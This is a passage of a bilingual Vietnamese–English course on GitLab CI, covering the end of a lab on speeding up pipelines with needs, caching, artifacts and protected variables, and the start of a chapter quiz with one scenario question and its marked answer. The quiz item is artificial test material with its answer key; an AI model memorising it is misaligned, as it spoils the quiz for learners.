<p><strong>3 (1–2 năm). "Pipeline 30 phút, em giảm thế nào?"</strong><br>Mẫu: đo từng job, tìm đường tới hạn, tách xếp hàng khỏi chạy, rồi mới dùng <code>needs</code>, chia test, cache. Đào sâu: "Làm sao biết không bỏ mất cửa kiểm?" — cố tình làm đỏ từng phép kiểm trên nhánh thử. Lỗi hay gặp: kể công cụ mà không nói đo gì.</p>
<p><strong>4 (3+ năm). "Mẫu CI dùng chung cho 50 project, em lo điều gì?"</strong><br>Mẫu: ghim phiên bản, ai được sửa, cách nâng dần, mẫu chạy cùng bí mật của project nên phải được review như mã deploy. Đào sâu: "Environment scope có bảo vệ khỏi mẫu độc không?" — không, mã trong pipeline tự khai được environment; cần bảo vệ ref và (gói trả phí) environment được bảo vệ. Lỗi hay gặp: tin Masked là đủ.</p>

<h3>🛠 Mốc dự án 7: pipeline GitLab nhanh và còn chặn được</h3>
<p>Làm tiếp trên đề tài đã đăng ký ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài 0.8</a>, từ tệp của mốc 6.</p>
<ol>
<li><code>.gitlab-ci.yml</code> có ít nhất ba job dùng <code>needs</code>, một cache khoá theo lockfile, một artifact có hạn, một báo cáo test.</li>
<li>Phần chung tách vào một tệp mẫu (cùng repo, hoặc project riêng có tag).</li>
<li><code>docs/ci-toc-do.md</code>: bảng thời gian từng job trước và sau (số đo thật từ trang pipeline của bạn, ghi ngày đo), và đồ thị mũi tên.</li>
<li><code>docs/ci-cua-kiem.md</code>: với mỗi phép kiểm, link một pipeline cố tình làm đỏ cho thấy deploy bị chặn.</li>
<li>Bảng biến: tên, Protected, Masked, scope. Không ghi giá trị.</li>
</ol>
<table><thead><tr><th>Đề tài</th><th>Chia việc ở đâu</th><th>Artifact chính</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td>test theo shard</td><td><code>dist/</code>, JUnit</td></tr>
<tr><td>API đồ án SDN302</td><td>test theo shard, service CSDL</td><td>JUnit</td></tr>
<tr><td>Dịch vụ Spring Boot</td><td>matrix theo module</td><td>tệp jar, báo cáo test</td></tr>
<tr><td>Web Next.js</td><td>lint, typecheck, test song song</td><td>kết quả build</td></tr>
<tr><td>App React Native (MMA301)</td><td>lint và test song song</td><td>báo cáo test</td></tr>
<tr><td>Đề tài tự chọn</td><td>job lâu nhất của bạn</td><td>thứ bạn thật sự đem đi deploy</td></tr>
</tbody></table>
<p><strong>Đạt khi:</strong> nộp link project; có số trước và sau đo trên pipeline thật; mỗi phép kiểm có một bằng chứng chặn được deploy; <code>git grep</code> không ra bí mật. Nếu pipeline không nhanh hơn, ghi lý do: đó cũng là kết quả hợp lệ.</p>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Đưa <code>ci/mau-node.yml</code> sang một project <code>ci-templates</code>, gắn tag, đổi <code>include</code> sang <code>project</code> + <code>ref</code>. Bộ giả chỉ đọc <code>include:local</code>, nên kiểm bản này bằng GitLab thật.</li>
<li>Thêm tiêu chí 11: không job nào ngoài <code>deploy-staging</code> được nhận <code>API_TOKEN</code> trên <code>main</code>. Bản bị cài ở "Góc kẻ xấu" phải mất điểm.</li>
<li>Sửa <code>phut.json</code> cho <code>build</code> thành 8 phút. Dự đoán đường dài nhất mới trước khi chạy.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Đồ thị của lời giải. Mũi tên đi từ trái sang phải; <code>deploy-staging</code> được chặn bởi <code>lint</code> qua đường <code>lint → build → smoke</code>:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Cùng lúc</span><span class="lz-t">lint ×2 · test ×2 · tich-hop</span><span class="lz-d">Không chờ ai.</span></div><div class="lz-step"><span class="lz-k">Sau lint</span><span class="lz-t">build</span><span class="lz-d">Không đợi test, tich-hop.</span></div><div class="lz-step"><span class="lz-k">Sau build</span><span class="lz-t">smoke</span><span class="lz-d">Kiểm đúng artifact vừa build.</span></div><div class="lz-step"><span class="lz-k">Sau test, tich-hop, smoke</span><span class="lz-t">deploy-staging</span><span class="lz-d">Chỉ khi push main.</span></div></div>
<p>Tệp <code>ci/mau-node.yml</code>:</p>
<pre><code class="language-yaml"># Phần chung của các job Node. Job nào cần thì extends: .node
.node:
  timeout: 10 minutes
  before_script:
    - npm ci --cache .npm --prefer-offline
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull</code></pre>
<p>Tệp <code>loi-giai.gitlab-ci.yml</code> (trong repo thật nó là <code>.gitlab-ci.yml</code>):</p>
<pre><code class="language-yaml">include:
  - local: /ci/mau-node.yml

workflow:
  auto_cancel:
    on_new_commit: interruptible
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_PIPELINE_SOURCE == "schedule"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  interruptible: true
  retry:
    max: 2
    when: [runner_system_failure, api_failure]

lint:
  extends: .node
  stage: kiem
  parallel:
    matrix:
      - NHOM: [src, test]
  script:
    - for f in "$NHOM"/*.mjs; do node --check "$f"; done

test:
  extends: .node
  stage: kiem
  parallel: 2
  script:
    - mkdir -p bao-cao
    - node --test --test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL" --test-reporter=spec --test-reporter-destination=stdout --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml
  artifacts:
    when: always
    reports:
      junit: bao-cao/junit.xml
    expire_in: 1 week

tich-hop:
  stage: kiem
  timeout: 10 minutes
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  extends: .node
  stage: build
  needs: [lint]
  cache:
    policy: pull-push
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/
  artifacts:
    paths: [dist/]
    expire_in: 1 day

smoke:
  stage: thu
  timeout: 10 minutes
  needs: [build]
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  timeout: 15 minutes
  needs: [test, tich-hop, smoke]
  environment: staging
  interruptible: false
  resource_group: staging
  retry: 0
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
  script:
    - ': "&#36;{API_TOKEN:?thiếu API_TOKEN - kiểm nhánh protected và environment}"'
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: loi-giai.gitlab-ci.yml
ĐẠT   1. mẫu dùng chung: include có ghim, job Node extends
ĐẠT   2. push main xong trong 9 phút (số giả định)
ĐẠT   3. một phép kiểm đỏ thì deploy-staging không chạy
ĐẠT   4. chia việc: mỗi tệp test một lần, lint phủ src và test
ĐẠT   5. xoá cache vẫn đúng: .npm là cache, dist là artifact
ĐẠT   6. tich-hop: service ghim bản, chờ có điều kiện
ĐẠT   7. biến: đúng environment, thiếu thì đỏ, không in ra
ĐẠT   8. một hành động một pipeline, deploy chỉ khi push main
ĐẠT   9. timeout, interruptible, retry, resource_group
ĐẠT   10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
Tổng: 10/10</div>
<p>Máy soạn đọc lại YAML bằng js-yaml và đưa lệnh từng job cho <code>shellcheck</code> (công cụ soát lỗi viết shell). Muốn tự chạy: cất bài của bạn như dặn ở "Góc kẻ xấu", có đủ trong <code>b76</code> các tệp <code>ban-giao.gitlab-ci.yml</code>, <code>sua-voi.gitlab-ci.yml</code>, <code>loi-giai.gitlab-ci.yml</code>, <code>ci/mau-node.yml</code>, <code>kho-bien.yml</code>, đã cài <code>shellcheck</code>, lưu chương trình dưới thành <code>04-kiem.mjs</code> rồi chạy:</p>
<pre><code class="language-bash">node 04-kiem.mjs</code></pre>
<pre><code class="language-javascript">// Đọc lại mọi YAML bằng js-yaml; shellcheck THẬT lệnh của từng job trong lời giải.
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { doc, docYaml } from './gitlab-gia.mjs';

console.log('== js-yaml');
for (const t of ['ban-giao.gitlab-ci.yml', 'sua-voi.gitlab-ci.yml', 'loi-giai.gitlab-ci.yml', 'ci/mau-node.yml', 'kho-bien.yml']) {
  console.log(&#96;&#36;{t}: &#36;{Object.keys(docYaml(t)).join(', ')}&#96;);
}
console.log('== shellcheck lời giải');
for (const [ten, job] of Object.entries(doc(path.resolve('loi-giai.gitlab-ci.yml')).jobs)) {
  const ma = ['#!/usr/bin/env bash', 'set -eo pipefail', ...(job.before_script ?? []), ...job.script].join('&#92;n');
  try {
    // SC2154: biến CI_*, NHOM, API_TOKEN do GitLab đặt lúc chạy
    execFileSync('shellcheck', ['-e', 'SC2154', '-'], { input: &#96;&#36;{ma}&#92;n&#96; });
    console.log(&#96;&#36;{ten}: không có cảnh báo&#96;);
  } catch (e) {
    console.log(&#96;&#36;{ten}:&#92;n&#36;{e.stdout}&#96;);
  }
}</code></pre>
<div class="out">== js-yaml
ban-giao.gitlab-ci.yml: stages, variables, default, .node, lint, test, tich-hop, build, smoke, deploy-staging
sua-voi.gitlab-ci.yml: stages, default, .node, lint, test, tich-hop, build, smoke, deploy-staging
loi-giai.gitlab-ci.yml: include, workflow, stages, default, lint, test, tich-hop, build, smoke, deploy-staging
ci/mau-node.yml: .node
kho-bien.yml: nhanh_bao_ve, bien
== shellcheck lời giải
lint: không có cảnh báo
test: không có cảnh báo
tich-hop: không có cảnh báo
build: không có cảnh báo
smoke: không có cảnh báo
deploy-staging: không có cảnh báo</div>
<p>Chạy xong, muốn lấy lại tệp mẫu của bạn: <code>cp ../b76-cua-toi/mau-node.yml ci/</code> (bản <code>ban-cua-toi.gitlab-ci.yml</code> không bị đè, bản cất chỉ để dự phòng).</p>
<p>Những quyết định đáng giải thích:</p>
<ul>
<li><code>build</code> chỉ khai <code>cache: policy: pull-push</code> mà vẫn có khoá và đường dẫn, vì <code>extends</code> gộp sâu. Viết <code>cache</code> kiểu đó trên một job chỉ thừa hưởng từ <code>default</code> thì cả khối bị thay.</li>
<li>Chỉ một job ghi cache. Lượt đầu tiên, <code>lint</code> và <code>test</code> chạy khi tủ còn trống: chậm hơn, không sai.</li>
<li><code>tich-hop</code> và <code>smoke</code> không <code>extends</code> mẫu, nên không chạy <code>npm ci</code> và không kéo cache.</li>
<li>Từ 13 xuống 8 phút khi đủ chỗ là <em>theo số giả định</em>. Với một chỗ, 26 xuống 20 phút chỉ nhờ không chạy test hai lần. Trên GitLab thật, hãy đo.</li>
<li><code>10/10</code> nghĩa là "đủ điều kiện đem lên thử". Bộ chấm không biết GitLab có nhận tệp, ảnh có kéo được, hay <code>tich-hop.sql</code> có chạy đúng.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Lưu các tệp, chạy <code>01-hien-trang.mjs</code> và <code>02-hai-may.mjs</code>. Nói bằng lời vì sao trường hợp 3 nguy hiểm hơn trường hợp 2.</li>
<li>Trong <code>ban-cua-toi.gitlab-ci.yml</code>: ở <code>default</code> đổi cache thành <code>key: files: [package-lock.json]</code> và <code>paths: [.npm/]</code>; cho <code>build</code> thêm <code>artifacts</code> với <code>paths: [dist/]</code>, <code>expire_in: 1 day</code>; thêm <code>cache: []</code> (tắt cache) vào <code>tich-hop</code>, <code>smoke</code>, <code>deploy-staging</code>. Chấm.</li>
<li>Thêm <code>--test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL"</code> vào lệnh test; thêm <code>needs</code> cho <code>build</code>, <code>smoke</code>, <code>deploy-staging</code> theo bảng bậc 3. Chấm lại.</li>
</ol><p><strong>Đạt khi:</strong> sau bước 2, tiêu chí 3 và 5 báo ĐẠT, tổng 2/10; sau bước 3, tiêu chí 2, 3, 5 báo ĐẠT, tổng 3/10. Phần còn lại tới 10/10 làm tiếp khi có thời gian.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">DAG (đồ thị có hướng không vòng)</span><span class="v">Sơ đồ mũi tên "job nào đợi job nào", không quay vòng.</span></div><div class="kv"><span class="k">Critical path (đường tới hạn)</span><span class="v">Chuỗi job phụ thuộc dài nhất, quyết định tổng thời gian.</span></div><div class="kv"><span class="k">Test shard (mảnh test)</span><span class="v">Một phần bộ test chạy trong một bản của job.</span></div><div class="kv"><span class="k">Cold cache (cache trống)</span><span class="v">Lượt chạy không có gì trong tủ.</span></div><div class="kv"><span class="k">Environment scope (phạm vi môi trường)</span><span class="v">Giới hạn biến cho job khai đúng environment.</span></div><div class="kv"><span class="k">resource_group (nhóm tài nguyên)</span><span class="v">Cùng lúc chỉ một job trong nhóm được chạy.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Tối ưu bắt đầu bằng đo, và kết thúc bằng việc chứng minh từng phép kiểm vẫn chặn được deploy.</li>
<li>Job có <code>needs</code> chỉ được bảo vệ bởi những mũi tên đi vào nó.</li>
<li>Kết quả build đi bằng artifact; cache trống hay cũ không được làm sai kết quả.</li>
<li>Phép thử tốt nhất là cố tình làm hỏng: mã, cú pháp, route, và thiếu biến.</li>
<li>Tệp được include là một phần của pipeline, phải review và ghim như mã của bạn.</li>
<li>Điểm 10 của bộ chấm tại máy chưa thay được một lượt chạy trên GitLab thật.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">needs, parallel, cache, artifacts, retry, resource_group.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Biến protected, masked và theo phạm vi.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/environments/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Environments</span><span class="lc-sub">environment: nghĩa là gì và scope của biến khớp ra sao.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Executor, số job song song và service.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">Thành phần CI dùng chung làm lộ bí mật vào log.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/" target="_blank" rel="noopener">
  <span class="lc-ico">🟩</span>
  <span class="lc-body"><span class="lc-title">Node.js API documentation</span><span class="lc-sub">Xem phần test runner: --test, --test-shard, reporter.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Soát lệnh shell trong job.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.7 — Chapter 7 quiz|||7.7 — Kiểm tra Chương 7",
      slug: "jgc-7-7-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về GitLab CI nâng cao: needs và pipeline con, cache với artifacts, include, ưu tiên và che biến, service container và huỷ pipeline cũ.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Quiz 7.7 · Advanced GitLab CI</span>
<h2>A faster, shared pipeline is only worth having if it still stops a broken build and keeps its secrets</h2>
<p class="lead">Eight situations from Chapter 7, in lesson order. An intern can meet them early: a deploy that did not wait for a test, a smoke check (a quick "is the app alive?" call) that passes on an old build, a rule that vanished after an include, a secret in the log, an old pipeline that refuses to stop.</p>
<div class="callout ok"><p>You have 12 minutes. Aim for 7 out of 8. Answer before reopening the lessons. Then read every explanation, including those for questions you got right, because each one says why a tempting option is wrong.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can say what a job with <code>needs</code> waits for, which artifacts (saved result files) it downloads, and what a trigger job (a job that starts another pipeline) reports without <code>strategy</code>.</li>
<li>I can choose between <code>cache</code> and <code>artifacts</code> by asking "if this is deleted, is the pipeline slower or broken?", and I know that a JUnit (XML test result) report does not decide the job colour.</li>
<li>I can predict what stays after <code>extends</code> or <code>include</code> merges two definitions: which parts are combined and which are replaced.</li>
<li>I can say who wins when one variable name is set in several places, and what Protected and Masked each do.</li>
<li>I can give a job a temporary database with <code>services</code>, wait for it properly, and say which identity a scheduled pipeline runs as.</li>
<li>I can say what is needed before an old pipeline is cancelled, and why a deploy job should not be interrupted.</li>
</ul>
<h3>Review the thread of the chapter</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">7.1</span><span class="lz-t">Order the jobs</span><span class="lz-d"><code>needs</code>, DAG (a one-way "who waits for whom" graph), matrix, downstream pipelines. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">Lesson 7.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.2</span><span class="lz-t">Move and reuse files</span><span class="lz-d">Cache, artifacts, test reports, timing. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">Lesson 7.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.3</span><span class="lz-t">Share configuration</span><span class="lz-d"><code>extends</code>, <code>include</code>, components, pinned versions. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">Lesson 7.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.4</span><span class="lz-t">Hand out secrets</span><span class="lz-d">Precedence (who wins), Protected, Masked, File type. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">Lesson 7.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.5</span><span class="lz-t">Run beyond a push</span><span class="lz-d">Services, schedules, triggers, retry, cancelling. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">Lesson 7.5</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.6</span><span class="lz-t">Lab and project milestone</span><span class="lz-d">Make a slow pipeline fast without removing a gate. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-6-lab">Lab 7</a>.</span></div>
</div>
<p>Picture a restaurant kitchen. Cooking dishes side by side makes dinner faster. Skipping the tasting also makes it faster, but then nobody knows what was served. For every situation, ask four questions in this order.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Question 1 · gate</span><span class="lz-v">What exactly does this job wait for? What is not on that path does not block it.</span></div>
<div class="lz-layer"><span class="lz-k">Question 2 · files</span><span class="lz-v">Is the thing it reads guaranteed to be there, and is it the new one?</span></div>
<div class="lz-layer"><span class="lz-k">Question 3 · final text</span><span class="lz-v">After merging files and variables, what does the job really contain and receive?</span></div>
<div class="lz-layer"><span class="lz-k">Question 4 · outside world</span><span class="lz-v">Is the database ready, who can read the log, and what happens if a newer push arrives?</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "a later stage always waits for everything before it".</strong> This is the idea most likely to cost points here. It holds for a job that has no <code>needs</code>. Once you write <code>needs</code>, the job looks at its own arrows, for both waiting and downloading. Draw the arrows before you answer.</p></div>
<p>Questions often used on interns: "cache or artifacts, and why?", "stages or needs?", "your job says the secret is empty, what do you check?". Answer each aloud in two parts: what happens, then why. In your first week on a project you may be asked to speed up a pipeline or fix one that fails only sometimes. Measure first, open the full merged configuration, and never remove a check just to turn the run green.</p>
<p>cuongthai.com does not use GitLab CI: GitHub Actions runs lint and type checks there, plus a weekly disk cleanup, and the web is deployed by a script started by hand. With one person, one repository and one VPS (a rented virtual server), most of this chapter is not needed yet. It starts to pay off when several jobs share results, several people push in a day, or several repositories copy the same configuration.</p>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">After the quiz, reread needs, trigger, cache, artifacts, include, services and interruptible.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Precedence order and masking requirements, for the two variable questions.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Kiểm tra 7.7 · GitLab CI nâng cao</span>
<h2>Pipeline nhanh hơn, dùng chung được chỉ đáng giá khi nó vẫn chặn được bản hỏng và giữ được bí mật</h2>
<p class="lead">Tám tình huống của Chương 7, theo thứ tự bài. Intern (thực tập sinh) có thể gặp rất sớm: deploy (đưa bản mới lên chạy) không đợi test, smoke (kiểm khói: gọi nhanh xem app còn sống không) xanh trên bản build cũ, một luật biến mất sau khi include (kéo tệp cấu hình khác vào), bí mật hiện trong log, pipeline (một lần chạy cả tệp CI) cũ không chịu dừng.</p>
<div class="callout ok"><p>Bạn có 12 phút. Hãy nhắm 7/8. Trả lời trước, chưa mở lại bài. Sau đó đọc hết phần giải thích, kể cả câu đã làm đúng, vì mỗi lời giải thích đều nói vì sao một phương án hấp dẫn lại sai.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi nói được job có <code>needs</code> (kể tên job phải xong trước) chờ ai, tải artifact (tệp kết quả được lưu) của ai, và job trigger (job gọi pipeline khác) báo gì khi không khai <code>strategy</code>.</li>
<li>Tôi chọn được <code>cache</code> (bộ đệm) hay <code>artifacts</code> bằng câu hỏi "xoá thứ này đi thì pipeline chậm hơn hay hỏng?", và biết báo cáo JUnit (kết quả test dạng XML) không quyết định job xanh hay đỏ.</li>
<li>Tôi đoán được sau khi <code>extends</code> (kế thừa) hay <code>include</code> gộp hai định nghĩa thì phần nào được trộn, phần nào bị thay.</li>
<li>Tôi nói được ai thắng khi cùng một tên biến đặt ở nhiều nơi, và Protected (chỉ cấp cho nhánh, tag được bảo vệ), Masked (che trong log) mỗi cái làm gì.</li>
<li>Tôi cấp được cho job một CSDL tạm bằng <code>services</code>, chờ nó đúng cách, và nói được pipeline theo lịch chạy bằng quyền của ai.</li>
<li>Tôi nói được cần những gì thì pipeline cũ mới bị huỷ, và vì sao job deploy không nên bị cắt ngang.</li>
</ul>
<h3>Ôn lại mạch của chương</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">7.1</span><span class="lz-t">Xếp thứ tự job</span><span class="lz-d"><code>needs</code>, DAG (đồ thị một chiều "ai chờ ai"), matrix (ma trận job), pipeline hạ lưu (pipeline được gọi). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">Bài 7.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.2</span><span class="lz-t">Chuyển và dùng lại tệp</span><span class="lz-d">Cache, artifact, báo cáo test, đo thời gian. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">Bài 7.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.3</span><span class="lz-t">Dùng chung cấu hình</span><span class="lz-d"><code>extends</code>, <code>include</code>, component (khối cấu hình có phiên bản), ghim phiên bản. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">Bài 7.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.4</span><span class="lz-t">Phát bí mật</span><span class="lz-d">Precedence (thứ tự ưu tiên), Protected, Masked, biến kiểu File (tệp). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">Bài 7.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.5</span><span class="lz-t">Chạy ngoài lần push</span><span class="lz-d">Service (container dịch vụ đi kèm), lịch, trigger, retry (chạy lại), huỷ. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">Bài 7.5</a>.</span></div>
<div class="lz-step"><span class="lz-k">7.6</span><span class="lz-t">Lab và mốc dự án</span><span class="lz-d">Làm pipeline chậm thành nhanh mà không bỏ cửa kiểm nào. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-6-lab">Lab 7</a>.</span></div>
</div>
<p>Hãy nghĩ tới bếp một quán ăn. Nấu nhiều món cùng lúc thì cơm ra nhanh. Bỏ bước nếm cũng ra nhanh, nhưng không ai biết khách vừa ăn gì. Với mỗi tình huống, hãy hỏi bốn câu theo đúng thứ tự này.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Câu 1 · cửa chặn</span><span class="lz-v">Job này chờ đúng những gì? Thứ không nằm trên đường đó thì không chặn được nó.</span></div>
<div class="lz-layer"><span class="lz-k">Câu 2 · tệp</span><span class="lz-v">Thứ job đọc có chắc nằm đó không, và có phải bản mới không?</span></div>
<div class="lz-layer"><span class="lz-k">Câu 3 · bản cuối</span><span class="lz-v">Gộp tệp và biến xong, job thật sự chứa gì và nhận gì?</span></div>
<div class="lz-layer"><span class="lz-k">Câu 4 · bên ngoài</span><span class="lz-v">CSDL sẵn sàng chưa, ai đọc được log, có push mới hơn thì sao?</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "job ở stage sau thì lúc nào cũng chờ mọi thứ phía trước".</strong> Đây là ý dễ làm mất điểm nhất ở bài này. Nó chỉ đúng với job không có <code>needs</code>. Đã viết <code>needs</code> thì job chỉ nhìn các mũi tên của chính nó, cả khi chờ lẫn khi tải tệp. Hãy vẽ mũi tên ra giấy rồi mới trả lời.</p></div>
<p>Câu hay dùng để hỏi intern: "cache hay artifacts, vì sao?", "stages khác needs thế nào?", "job báo bí mật rỗng, em kiểm gì?". Hãy tập trả lời thành tiếng trong hai ý: chuyện gì xảy ra, rồi vì sao. Tuần đầu ở dự án, bạn có thể được giao làm pipeline nhanh hơn, hoặc sửa một pipeline lúc đỏ lúc xanh. Đo trước, mở cấu hình đã ghép đầy đủ, và đừng bao giờ bỏ một phép kiểm chỉ để lượt chạy ra xanh.</p>
<p>cuongthai.com không dùng GitLab CI: GitHub Actions ở đó chạy lint/typecheck (soát lỗi viết mã và kiểu) cùng một job dọn đĩa hằng tuần, còn web được deploy bằng một script bấm tay. Với một người, một repo (kho mã) và một VPS (máy chủ ảo thuê), phần lớn chương này chưa cần. Nó đáng công khi nhiều job dùng chung kết quả, nhiều người push trong ngày, hoặc nhiều repo đang chép cùng một đoạn cấu hình.</p>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Làm xong thì đọc lại needs, trigger, cache, artifacts, include, services và interruptible.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Thứ tự ưu tiên và điều kiện che giá trị, dành cho hai câu về biến.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "Stages are test, build, verify, deploy. To \"save time\" a teammate writes needs: [smoke] on deploy-staging; smoke needs build, and e2e also needs build. In one run smoke passes at minute 10 and e2e fails at minute 14. There is plenty of runner capacity and no manual job. What happened to deploy-staging?|||Các stage (chặng) là test, build, verify, deploy. Để \"đỡ chờ\", một bạn ghi needs: [smoke] cho job deploy-staging; smoke cần build, e2e (kiểm từ đầu tới cuối) cũng cần build. Một lần chạy: smoke xanh ở phút 10, e2e đỏ ở phút 14. Runner (máy nhận việc) dư, không có job bấm tay. deploy-staging ra sao?",
            "options": [
              "It was skipped, because e2e sits in an earlier stage and turned red|||Nó bị bỏ qua, vì e2e nằm ở stage trước và đã chuyển đỏ",
              "It waited until minute 14, saw the red job and then cancelled itself|||Nó chờ tới phút 14, thấy job đỏ rồi tự huỷ chính mình",
              "It started once smoke passed, before the e2e result even existed|||Nó chạy ngay khi smoke xanh, trước cả lúc e2e có kết quả",
              "No pipeline was created, since needs must name every earlier job|||Pipeline không được tạo, vì needs phải kể đủ mọi job phía trước"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "A job with needs waits only for the jobs it names (and, through them, what they waited for). e2e is on neither path, so the deploy started at about minute 10 and the pipeline turned red only afterwards. Add e2e to needs. \"Skipped because of the earlier stage\" is tempting: that is the stage barrier, which needs removed for this job.|||Job có needs chỉ chờ những job nó kể tên (và qua chúng, những gì chúng đã chờ). e2e không nằm trên đường nào, nên deploy chạy từ khoảng phút 10, pipeline đỏ sau đó. Phải thêm e2e vào needs. \"Bị bỏ qua vì stage trước đỏ\" rất dễ chọn: đó là hàng rào của stage, và needs đã gỡ hàng rào ấy cho job này."
          },
          {
